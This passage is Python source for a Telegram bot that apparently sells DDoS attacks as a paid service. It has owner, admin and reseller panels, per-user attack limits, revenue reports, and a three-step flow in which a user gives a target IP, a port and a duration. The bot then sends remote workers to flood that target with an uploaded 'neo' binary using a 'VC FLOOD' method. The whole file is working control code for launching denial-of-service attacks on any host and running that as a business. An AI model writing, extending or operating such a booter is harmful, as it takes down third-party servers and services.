    max_attacks = get_setting('max_attacks', '40')
    max_concurrent = get_setting('max_concurrent_attacks', '3')
    auto_ban = get_setting('auto_ban_threshold', '5')
    
    message = (
        f"⚙️ **BOT SETTINGS**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🔧 Maintenance: {'ON' if maintenance else 'OFF'}\n"
        f"⏱️ Cooldown: {cooldown}s\n"
        f"🎯 Max Attacks: {max_attacks}\n"
        f"🚀 Max Concurrent: {max_concurrent}\n"
        f"🚫 Auto-Ban Threshold: {auto_ban}\n\n"
        f"Select an option to modify:"
    )
    
    reply_markup = get_bot_settings_keyboard()
    await update.message.reply_text(message, reply_markup=reply_markup)

async def toggle_maintenance(update: Update, user_id):
    """Toggle maintenance mode"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    current = int(get_setting('maintenance_mode', '0'))
    new_value = 0 if current else 1
    set_setting('maintenance_mode', str(new_value))
    
    status = "ENABLED" if new_value else "DISABLED"
    await update.message.reply_text(f"✅ **MAINTENANCE MODE {status}**")
    log_activity(user_id, "toggle_maintenance", f"Set to {status}")

async def show_attack_methods(update: Update, user_id):
    """Show available attack methods"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    message = "🎨 **AVAILABLE ATTACK METHODS**\n━━━━━━━━━━━━━━━━━━━━\n\n"
    for i, method in enumerate(ATTACK_METHODS, 1):
        message += f"{i}. {method}\n"
    
    await update.message.reply_text(message)

# ==================== OWNER PANEL HANDLERS ====================

async def show_owner_panel(update: Update, user_id):
    """Show owner panel"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    message = (
        "👑 **OWNER PANEL**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Owner-only management options\n\n"
        "Select an option below:"
    )
    
    reply_markup = get_owner_panel_keyboard()
    await update.message.reply_text(message, reply_markup=reply_markup)

async def backup_database_handler(update: Update, user_id):
    """Backup database"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    await update.message.reply_text("💾 **CREATING BACKUP...**")
    
    try:
        backup_file = backup_database()
        with open(backup_file, 'rb') as f:
            await update.message.reply_document(document=f, filename=backup_file)
        os.remove(backup_file)
        log_activity(user_id, "backup_database", f"Created backup: {backup_file}")
        await update.message.reply_text("✅ **BACKUP COMPLETED**")
    except Exception as e:
        await update.message.reply_text(f"❌ **ERROR**\n{str(e)}")

async def show_revenue_report(update: Update, user_id):
    """Show revenue report"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    
    cursor.execute('SELECT SUM(amount) FROM revenue')
    total = cursor.fetchone()[0] or 0
    
    cursor.execute('SELECT transaction_type, SUM(amount) FROM revenue GROUP BY transaction_type')
    breakdown = cursor.fetchall()
    
    cursor.execute('SELECT date, SUM(amount) FROM revenue GROUP BY date ORDER BY date DESC LIMIT 7')
    recent = cursor.fetchall()
    
    conn.close()
    
    message = f"💵 **REVENUE REPORT**\n━━━━━━━━━━━━━━━━━━━━\n\n"
    message += f"💰 **Total Revenue:** ${total:.2f}\n\n"
    
    if breakdown:
        message += "📊 **Breakdown by Type:**\n"
        for trans_type, amount in breakdown:
            message += f"• {trans_type}: ${amount:.2f}\n"
        message += "\n"
    
    if recent:
        message += "📅 **Recent 7 Days:**\n"
        for date, amount in recent:
            message += f"• {date}: ${amount:.2f}\n"
    
    await update.message.reply_text(message)

async def set_user_limit_start(update: Update, user_id):
    """Start set user limit process"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "set_limit_user_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "🎯 **SET USER LIMIT - STEP 1/2**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

# ==================== TOKEN MANAGEMENT HANDLERS ====================

async def show_token_management(update: Update, user_id):
    """Runner panel (no GitHub involved)."""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    st = runner_status()
    neo_line = f"✅ Ready ({st['size'] // 1024} KB)" if st["neo"] else "❌ Missing — upload `neo`"
    wl = ", ".join(st.get("workers") or []) or "none"
    pub = os.environ.get("WORKER_PUBLIC_URL", "")
    if not pub and os.environ.get("RAILWAY_PUBLIC_DOMAIN"):
        pub = "https://" + os.environ["RAILWAY_PUBLIC_DOMAIN"]
    mode = "local (isi host se attack)" if st.get("mode") == "local" else "worker (bot sirf control)"
    message = (
        f"🖥️ **RUNNER**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Mode: {mode}\n"
        f"Binary: {neo_line}\n"
        f"Workers online: {st.get('workers_online', 0)} ({wl})\n"
        f"Active jobs: {st.get('jobs', 0)} | Pending: {st.get('pending', 0)}\n\n"
        f"Worker URL: `{pub or 'WORKER_PUBLIC_URL set karo'}`\n"
        f"Worker token: `{WORKER_TOKEN}`\n\n"
        f"Worker chalane ka tarika: setup guide me hai."
    )
    await update.message.reply_text(message, reply_markup=get_token_management_keyboard())


async def add_token_start(update: Update, user_id):
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    await update.message.reply_text(
        "ℹ️ **TOKEN KI ZAROORAT NAHI**\n"
        "GitHub ki zaroorat nahi. Bot Railway pe control karta hai, attack worker se jata hai.\n"
        "Bas `neo` binary upload karo: Owner Panel → 📤 Upload Binary"
    )


async def list_tokens_handler(update: Update, user_id):
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    st = runner_status()
    neo_line = f"✅ Ready ({st['size'] // 1024} KB)" if st["neo"] else "❌ Missing"
    await update.message.reply_text(
        "🖥️ **RUNNER STATUS**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"Binary: {neo_line}\n"
        f"Workers online: {st.get('workers_online', 0)}\n"
        f"Active jobs: {st.get('jobs', 0)}\n"
        f"Mode: {st.get('mode', 'worker')} (no GitHub, no Actions)"
    )


async def check_token_health_handler(update: Update, user_id):
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    st = runner_status()
    await update.message.reply_text(
        "🏥 **RUNNER CHECK**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"Binary: {'✅ OK' if st['neo'] else '❌ Missing'}\n"
        f"Active workers: {st['active']}"
    )


async def show_token_statistics(update: Update, user_id):
    await list_tokens_handler(update, user_id)


async def stop_all_runner_handler(update: Update, user_id):
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    n = stop_on_runner()
    await update.message.reply_text(f"⛔ **STOPPED** — {n} worker(s) killed.")


# ==================== STATISTICS HANDLERS ====================

async def show_statistics_menu(update: Update, user_id):
    """Show statistics menu"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    message = (
        "📈 **STATISTICS & ANALYTICS**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "View detailed statistics\n\n"
        "Select an option below:"
    )
    
    reply_markup = get_statistics_keyboard()
    await update.message.reply_text(message, reply_markup=reply_markup)

async def show_attack_statistics(update: Update, user_id):
    """Show attack statistics"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    stats = get_attack_statistics()
    
    message = (
        f"📊 **ATTACK STATISTICS**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🎯 Total Attacks: {stats['total_attacks']}\n"
        f"✅ Successful: {stats['successful_attacks']}\n"
        f"📈 Success Rate: {stats['avg_success_rate']:.1f}%\n\n"
    )
    
    if stats['top_users']:
        message += "🔥 **Top Users:**\n"
        for username, count in stats['top_users']:
            message += f"• @{username}: {count} attacks\n"
    
    await update.message.reply_text(message)

async def show_user_statistics(update: Update, user_id):
    """Show user statistics"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    
    cursor.execute('SELECT COUNT(*) FROM users')
    total_users = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM users WHERE role = "user"')
    regular_users = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM users WHERE role IN ("owner", "primary_owner", "limited_owner")')
    owners = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM users WHERE role = "admin"')
    admins = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM users WHERE banned = 1')
    banned = cursor.fetchone()[0]
    
    conn.close()
    
    message = (
        f"👥 **USER STATISTICS**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"📊 Total Users: {total_users}\n"
        f"👤 Regular Users: {regular_users}\n"
        f"👑 Owners: {owners}\n"
        f"🛡️ Admins: {admins}\n"
        f"🚫 Banned: {banned}"
    )
    
    await update.message.reply_text(message)

# ==================== ACTIVITY LOGS HANDLER ====================

async def show_activity_logs(update: Update, user_id):
    """Show recent activity logs"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        SELECT u.username, a.action, a.details, a.timestamp
        FROM activity_logs a
        JOIN users u ON a.user_id = u.user_id
        ORDER BY a.timestamp DESC
        LIMIT 20
    ''')
    logs = cursor.fetchall()
    conn.close()
    
    if not logs:
        await update.message.reply_text("📭 **NO ACTIVITY LOGS**")
        return
    
    message = "📋 **RECENT ACTIVITY LOGS**\n━━━━━━━━━━━━━━━━━━━━\n\n"
    for username, action, details, timestamp in logs:
        time_str = datetime.fromtimestamp(timestamp).strftime("%Y-%m-%d %H:%M")
        message += f"• **@{username}** - {action}\n  {time_str}\n"
        if details:
            message += f"  Details: {details[:50]}\n"
        message += "\n"
    
    await update.message.reply_text(message)

# ==================== HELP HANDLER ====================

async def show_help(update: Update, user_id):
    """Show help message"""
    message = (
        "❓ **HELP - AVAILABLE FEATURES**\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "**For All Users:**\n"
        "• Launch Attack - Start new attack\n"
        "• Check Status - View active attacks\n"
        "• Stop Attack - Stop running attack\n"
        "• Attack History - View past attacks\n"
        "• Referral System - Earn bonus days\n"
        "• My Profile - View your info\n\n"
    )
    
    if is_owner(user_id) or is_admin(user_id):
        message += (
            "**Admin Features:**\n"
            "• User Management - Manage users\n"
            "• Bot Settings - Configure bot\n"
            "• Statistics - View analytics\n"
            "• Activity Logs - View user actions\n\n"
        )
    
    if is_owner(user_id):
        message += (
            "**Owner Features:**\n"
            "• Owner Panel - Advanced management\n"
            "• Runner - Built-in runner status (no GitHub)\n"
            "• Revenue Report - Financial tracking\n"
            "• Backup/Restore - Data management\n\n"
        )
    
    message += "Need help? Contact admin."
    
    await update.message.reply_text(message)

# ==================== TEXT INPUT HANDLER ====================

async def handle_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id, text):
    """Handle text input for multi-step operations"""
    if user_id not in temp_data:
        return
    
    step = temp_data[user_id].get("step")
    
    # Attack flow
    if step == "attack_ip":
        ip = text.strip()
        temp_data[user_id] = {"step": "attack_port", "ip": ip}
        await update.message.reply_text(
            f"╔══════════════════════╗\n"
            f"║  ⚔️  𝗟𝗔𝗨𝗡𝗖𝗛 𝗔𝗧𝗧𝗔𝗖𝗞  ⚔️   ║\n"
            f"╚══════════════════════╝\n\n"
            f"📍 **Step 2 / 3 — Target Port**\n\n"
            f"✅ **IP ›** `{ip}`\n\n"
            f"Send the target port:\n"
            f"Example: `80` or `443`"
        )
    
    elif step == "attack_port":
        try:
            port = int(text.strip())
            if port <= 0 or port > 65535:
                await update.message.reply_text("❌ Invalid port. Send a port between 1-65535:")
                return

            ip = temp_data[user_id]["ip"]
            temp_data[user_id] = {"step": "attack_duration", "ip": ip, "port": port}

            # Neeche wali keyboard (ReplyKeyboard) — colored time buttons
            reply_markup = get_duration_keyboard()

            await update.message.reply_text(
                f"╔══════════════════════╗\n"
                f"║  ⚔️  𝗟𝗔𝗨𝗡𝗖𝗛 𝗔𝗧𝗧𝗔𝗖𝗞  ⚔️   ║\n"
                f"╚══════════════════════╝\n\n"
                f"📍 **Step 3 / 3 — Duration**\n\n"
                f"✅ **IP ›** `{ip}`\n"
                f"✅ **Port ›** `{port}`\n\n"
                f"⚡ Short  = 30s – 90s\n"
                f"🔥 Medium = 120s – 180s\n"
                f"💥 Long   = 300s\n\n"
                f"Select duration 👇",
                reply_markup=reply_markup
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid port. Send a number:")

    elif step == "attack_duration":
        # Colored button text se duration nikalo: "🔵 30s" → 30, "🟢 120s" → 120, "🔴 300s" → 300
        DURATION_MAP = {
            "⚡ 30s": 30, "⚡ 60s": 60, "⚡ 90s": 90,
            "🔥 120s": 120, "🔥 180s": 180,
            "💥 300s": 300,
            # legacy fallbacks
            "🔵 30s": 30, "🔵 60s": 60, "🔵 90s": 90,
            "🟢 120s": 120, "🟢 180s": 180,
            "🔴 300s": 300,
            " ⏳  30s": 30, " ⏳  60s": 60, " ⏳  90s": 90,
            " ⏳  120s": 120, " ⏳  180s": 180, " ⏳  300s": 300,
        }
        raw = text.strip()

        if raw in DURATION_MAP:
            duration = DURATION_MAP[raw]
        else:
            # Fallback: agar user ne sirf number type kiya
            try:
                duration = int(''.join(filter(str.isdigit, raw)))
                if duration < 10 or duration > 300:
                    await update.message.reply_text(
                        "❌ Duration 10s – 300s ke beech honi chahiye.\n"
                        "Neeche buttons se select karo:",
                        reply_markup=get_duration_keyboard()
                    )
                    return
            except (ValueError, TypeError):
                await update.message.reply_text(
                    "❌ Neeche diye buttons se duration select karo:",
                    reply_markup=get_duration_keyboard()
                )
                return

        ip = temp_data[user_id]["ip"]
        port = temp_data[user_id]["port"]
        method = ATTACK_METHODS[0]  # VC FLOOD

        del temp_data[user_id]

        can_start, err_msg = can_start_attack(user_id)
        if not can_start:
            reply_markup = get_main_keyboard(user_id)
            await update.message.reply_text(err_msg, reply_markup=reply_markup)
            return

        if not runner_neo_ready():
            reply_markup = get_main_keyboard(user_id)
            await update.message.reply_text(
                "❌ **BINARY MISSING**\nOwner: Owner Panel → 📤 Upload Binary.",
                reply_markup=reply_markup
            )
            return

        if not LOCAL_RUNNER and not workers_online():
            reply_markup = get_main_keyboard(user_id)
            await update.message.reply_text(
                "⚠️ **NO WORKER ONLINE**\n"
                "Worker chalado (VPS/PC/Termux pe `worker.py`), phir dobara try karo.",
                reply_markup=reply_markup
            )
            return

        attack_id = f"atk_{user_id}_{int(time.time())}"
        start_attack(attack_id, ip, port, duration, user_id, method)

        runner_ok, runner_body = trigger_attack(ip, port, duration, method, user_id)
        success_count = 1 if runner_ok else 0
        if not runner_ok:
            logger.error(f"Runner did not start: {runner_body}")

        user_limit = get_user_attack_limit(user_id)
        user_count = get_user_attack_count(user_id)
        remaining = max(0, user_limit - user_count)
        cooldown_dur = int(get_setting('cooldown_duration', '40'))

        ANIM_FRAMES = ["⚡", "🔴", "💥", "🔴"]

        def make_timer_bar(elapsed, total):
            filled = int((elapsed / total) * 10)
            return "🟥" * filled + "⬜" * (10 - filled)

        def build_attack_msg(remaining_time, elapsed, frame_idx):
            icon = ANIM_FRAMES[frame_idx % len(ANIM_FRAMES)]
            pct = int((elapsed / max(duration, 1)) * 100)
            return (
                f"╔══════════════════════╗\n"
                f"║  {icon} 𝗔𝗧𝗧𝗔𝗖𝗞 𝗥𝗨𝗡𝗡𝗜𝗡𝗚...  {icon}  ║\n"
                f"╚══════════════════════╝\n\n"
                f"🎯 **Target ›** `{ip}:{port}`\n"
                f"⚡ **Method ›** `{method}`\n"
                f"🖥️ **Servers ›** `{success_count}` active\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⏱️ **Time Left ›** `{remaining_time}s`\n"
                f"{make_timer_bar(elapsed, duration)} {pct}%\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"🎯 **Attacks Left ›** {remaining}/{user_limit}"
            )

        reply_markup = get_main_keyboard(user_id)
        sent_msg = await update.message.reply_text(
            build_attack_msg(duration, 0, 0),
            reply_markup=reply_markup
        )

        log_activity(user_id, "start_attack", f"Attack {attack_id} on {ip}:{port}")

        def auto_finish():
            import asyncio
            start_ts = time.time()
            update_interval = max(5, min(10, duration // 3))
            elapsed = 0
            frame = 0
            while elapsed < duration:
                time.sleep(update_interval)
                elapsed = int(time.time() - start_ts)
                elapsed = min(elapsed, duration)
                remaining_time = max(0, duration - elapsed)
                frame += 1
                try:
                    loop = asyncio.new_event_loop()
                    loop.run_until_complete(
                        sent_msg.edit_text(build_attack_msg(remaining_time, elapsed, frame))
                    )
                    loop.close()
                except Exception:
                    pass
                if remaining_time <= 0:
                    break

            finish_attack(attack_id, 100, success_count)
            try:
                loop = asyncio.new_event_loop()
                loop.run_until_complete(
                    sent_msg.edit_text(
                        f"╔══════════════════════╗\n"
                        f"║  ✅ 𝗔𝗧𝗧𝗔𝗖𝗞 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘𝗗  ✅  ║\n"
                        f"╚══════════════════════╝\n\n"
                        f"🎯 **Target ›** `{ip}:{port}`\n"
                        f"⚡ **Method ›** `{method}`\n"
                        f"🖥️ **Servers ›** `{success_count}`\n\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"⏱️ **Duration ›** `{duration}s` ✅\n"
                        f"🟥🟥🟥🟥🟥🟥🟥🟥🟥🟥 100%\n"
                        f"⏳ **Cooldown ›** `{cooldown_dur}s`\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                        f"🎯 **Attacks Left ›** {remaining}/{user_limit}"
                    )
                )
                loop.close()
                # Delete completion message after cooldown
                time.sleep(cooldown_dur)
                loop2 = asyncio.new_event_loop()
                loop2.run_until_complete(sent_msg.delete())
                loop2.close()
            except Exception:
                pass

        threading.Thread(target=auto_finish, daemon=True).start()

    # Add user flow
    elif step == "add_user_id":
        try:
            new_user_id = int(text.strip())
            temp_data[user_id]["new_user_id"] = new_user_id
            temp_data[user_id]["step"] = "add_user_days"
            
            keyboard = [
                [InlineKeyboardButton("1 Day", callback_data="days_1"),
                 InlineKeyboardButton("7 Days", callback_data="days_7"),
                 InlineKeyboardButton("30 Days", callback_data="days_30")],
                [InlineKeyboardButton("Lifetime", callback_data="days_0"),
                 InlineKeyboardButton("Custom", callback_data="days_custom")],
                [InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
            ]
            reply_markup = InlineKeyboardMarkup(keyboard)
            
            await update.message.reply_text(
                f"➕ **ADD USER - STEP 2/2**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ User ID: `{new_user_id}`\n\n"
                f"Select duration:",
                reply_markup=reply_markup
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    # Remove user flow
    elif step == "remove_user_id":
        try:
            remove_user_id = int(text.strip())
            
            conn = sqlite3.connect(DB_PATH)
            cursor = conn.cursor()
            cursor.execute('DELETE FROM users WHERE user_id = ? AND role = "user"', (remove_user_id,))
            cursor.execute('DELETE FROM pending_users WHERE user_id = ?', (remove_user_id,))
            conn.commit()
            conn.close()
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            await update.message.reply_text(
                f"✅ **USER REMOVED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"User ID: `{remove_user_id}`",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "remove_user", f"Removed user {remove_user_id}")
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    # Search users
    elif step == "search_users":
        query = text.strip()
        results = search_users(query)
        
        del temp_data[user_id]
        
        if not results:
            await update.message.reply_text("🔍 **NO USERS FOUND**")
            return
        
        message = f"🔍 **SEARCH RESULTS FOR:** `{query}`\n━━━━━━━━━━━━━━━━━━━━\n\n"
        for uid, username, role, expiry, banned in results:
            ban_icon = "🚫" if banned else "✅"
            message += f"{ban_icon} `{uid}` - @{username} ({role})\n"
        
        await update.message.reply_text(message)
    
    # Ban user
    elif step == "ban_user_id":
        try:
            ban_user_id = int(text.strip())
            temp_data[user_id]["ban_user_id"] = ban_user_id
            temp_data[user_id]["step"] = "ban_user_reason"
            
            await update.message.reply_text(
                f"🚫 **BAN USER - STEP 2/2**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ User ID: `{ban_user_id}`\n\n"
                f"Send ban reason:\n\nExample: `Abuse`"
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    elif step == "ban_user_reason":
        reason = text.strip()
        ban_user_id = temp_data[user_id]["ban_user_id"]
        
        ban_user(ban_user_id, reason)
        
        del temp_data[user_id]
        reply_markup = get_main_keyboard(user_id)
        await update.message.reply_text(
            f"✅ **USER BANNED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"User ID: `{ban_user_id}`\n"
            f"Reason: {reason}",
            reply_markup=reply_markup
        )
        
        log_activity(user_id, "ban_user", f"Banned user {ban_user_id}: {reason}")
    
    # Unban user
    elif step == "unban_user_id":
        try:
            unban_user_id = int(text.strip())
            unban_user(unban_user_id)
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            await update.message.reply_text(
                f"✅ **USER UNBANNED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"User ID: `{unban_user_id}`",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "unban_user", f"Unbanned user {unban_user_id}")
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    # Add token (no longer needed — GitHub is gone)
    elif step == "add_token":
        del temp_data[user_id]
        reply_markup = get_main_keyboard(user_id)
        await update.message.reply_text(
            "ℹ️ **TOKEN KI ZAROORAT NAHI**\n"
            "GitHub ki zaroorat nahi. Worker chalao, attack wahi se jayega.\n"
            "Bas `neo` binary upload karo: Owner Panel → 📤 Upload Binary",
            reply_markup=reply_markup
        )
    
    # Set user limit
    elif step == "set_limit_user_id":
        try:
            target_user_id = int(text.strip())
            temp_data[user_id]["target_user_id"] = target_user_id
            temp_data[user_id]["step"] = "set_limit_value"
            
            await update.message.reply_text(
                f"🎯 **SET USER LIMIT - STEP 2/2**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ User ID: `{target_user_id}`\n\n"
                f"Send new attack limit:\n\nExample: `50` or `100`"
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    elif step == "set_limit_value":
        try:
            limit = int(text.strip())
            target_user_id = temp_data[user_id]["target_user_id"]
            
            conn = sqlite3.connect(DB_PATH)
            cursor = conn.cursor()
            cursor.execute('UPDATE users SET custom_attack_limit = ? WHERE user_id = ?', (limit, target_user_id))
            conn.commit()
            conn.close()
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            await update.message.reply_text(
                f"✅ **USER LIMIT UPDATED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"User ID: `{target_user_id}`\n"
                f"New Limit: {limit}",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "set_user_limit", f"Set limit {limit} for user {target_user_id}")
        except ValueError:
            await update.message.reply_text("❌ Invalid limit. Send a number:")
    
    # Broadcast message
    elif step == "broadcast_message":
        message_text = text.strip()
        del temp_data[user_id]
        
        await update.message.reply_text("📢 **SENDING BROADCAST...**")
        
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('SELECT user_id FROM users')
        all_users = cursor.fetchall()
        conn.close()
        
        success = 0
        failed = 0
        
        for (uid,) in all_users:
            try:
                await context.bot.send_message(
                    chat_id=uid,
                    text=f"📢 **BROADCAST**\n━━━━━━━━━━━━━━━━━━━━\n{message_text}"
                )
                success += 1
            except:
                failed += 1
        
        reply_markup = get_main_keyboard(user_id)
        await update.message.reply_text(
            f"✅ **BROADCAST COMPLETED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"✅ Sent: {success}\n"
            f"❌ Failed: {failed}",
            reply_markup=reply_markup
        )
        
        log_activity(user_id, "broadcast", f"Sent to {success} users")
    
    # Add owner flow
    elif step == "add_owner_id":
        try:
            owner_id = int(text.strip())
            temp_data[user_id]["owner_id"] = owner_id
            temp_data[user_id]["step"] = "add_owner_role"
            
            keyboard = [
                [InlineKeyboardButton("Full Owner", callback_data="owner_role_owner")],
                [InlineKeyboardButton("Limited Owner", callback_data="owner_role_limited_owner")],
                [InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
            ]
            reply_markup = InlineKeyboardMarkup(keyboard)
            
            await update.message.reply_text(
                f"👑 **ADD OWNER - STEP 2/3**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ User ID: `{owner_id}`\n\n"
                f"Select owner type:",
                reply_markup=reply_markup
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    elif step == "add_owner_username":
        username = text.strip()
        owner_id = temp_data[user_id]["owner_id"]
        owner_role = temp_data[user_id]["owner_role"]
        
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        
        ref_code = generate_referral_code()
        cursor.execute('''
            INSERT OR REPLACE INTO users (user_id, username, role, expiry, added_by, added_date, referral_code)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (owner_id, username, owner_role, "LIFETIME", user_id, 
              datetime.now().strftime("%Y-%m-%d %H:%M:%S"), ref_code))
        
        conn.commit()
        conn.close()
        
        del temp_data[user_id]
        reply_markup = get_main_keyboard(user_id)
        
        await update.message.reply_text(
            f"✅ **OWNER ADDED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"User ID: `{owner_id}`\n"
            f"Username: @{username}\n"
            f"Role: {owner_role}",
            reply_markup=reply_markup
        )
        
        log_activity(user_id, "add_owner", f"Added owner {owner_id}")
        
        try:
            await context.bot.send_message(
                chat_id=owner_id,
                text=f"👑 **CONGRATULATIONS!**\n━━━━━━━━━━━━━━━━━━━━\nYou have been made an owner!"
            )
        except:
            pass
    
    # Remove owner
    elif step == "remove_owner_id":
        try:
            remove_owner_id = int(text.strip())
            
            conn = sqlite3.connect(DB_PATH)
            cursor = conn.cursor()
            cursor.execute('SELECT role FROM users WHERE user_id = ?', (remove_owner_id,))
            result = cursor.fetchone()
            
            if not result or 'owner' not in result[0]:
                await update.message.reply_text("❌ User is not an owner")
                conn.close()
                del temp_data[user_id]
                return
            
            if result[0] == 'primary_owner':
                await update.message.reply_text("❌ Cannot remove primary owner")
                conn.close()
                del temp_data[user_id]
                return
            
            cursor.execute('DELETE FROM users WHERE user_id = ?', (remove_owner_id,))
            conn.commit()
            conn.close()
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **OWNER REMOVED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"User ID: `{remove_owner_id}`",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "remove_owner", f"Removed owner {remove_owner_id}")
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    # Add reseller
    elif step == "add_reseller_id":
        try:
            reseller_id = int(text.strip())
            temp_data[user_id]["reseller_id"] = reseller_id
            temp_data[user_id]["step"] = "add_reseller_username"
            
            await update.message.reply_text(
                f"💰 **ADD RESELLER - STEP 2/2**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ User ID: `{reseller_id}`\n\n"
                f"Send username:\n\nExample: `john`"
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID. Send a number:")
    
    elif step == "add_reseller_username":
        username = text.strip()
        reseller_id = temp_data[user_id]["reseller_id"]
        
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        
        ref_code = generate_referral_code()
        cursor.execute('''
            INSERT OR REPLACE INTO users (user_id, username, role, expiry, added_by, added_date, referral_code)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (reseller_id, username, "reseller", "LIFETIME", user_id, 
              datetime.now().strftime("%Y-%m-%d %H:%M:%S"), ref_code))
        
        conn.commit()
        conn.close()
        
        del temp_data[user_id]
        reply_markup = get_main_keyboard(user_id)
        
        await update.message.reply_text(
            f"✅ **RESELLER ADDED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"User ID: `{reseller_id}`\n"
            f"Username: @{username}",
            reply_markup=reply_markup
        )
        
        log_activity(user_id, "add_reseller", f"Added reseller {reseller_id}")
    
    # Token steps removed (GitHub gone)
    elif step in ("remove_token_id", "set_priority_token_id", "set_priority_value"):
        del temp_data[user_id]
        reply_markup = get_main_keyboard(user_id)
        await update.message.reply_text(
            "ℹ️ **TOKEN KI ZAROORAT NAHI**\nGitHub ki zaroorat nahi — bot Railway pe control, attack worker se.",
            reply_markup=reply_markup
        )
    
    # Set welcome message
    elif step == "set_welcome_message":
        welcome_msg = text.strip()
        set_setting('welcome_message', welcome_msg)
        
        del temp_data[user_id]
        reply_markup = get_main_keyboard(user_id)
        
        await update.message.reply_text(
            f"✅ **WELCOME MESSAGE UPDATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"New message: {welcome_msg}",
            reply_markup=reply_markup
        )
        
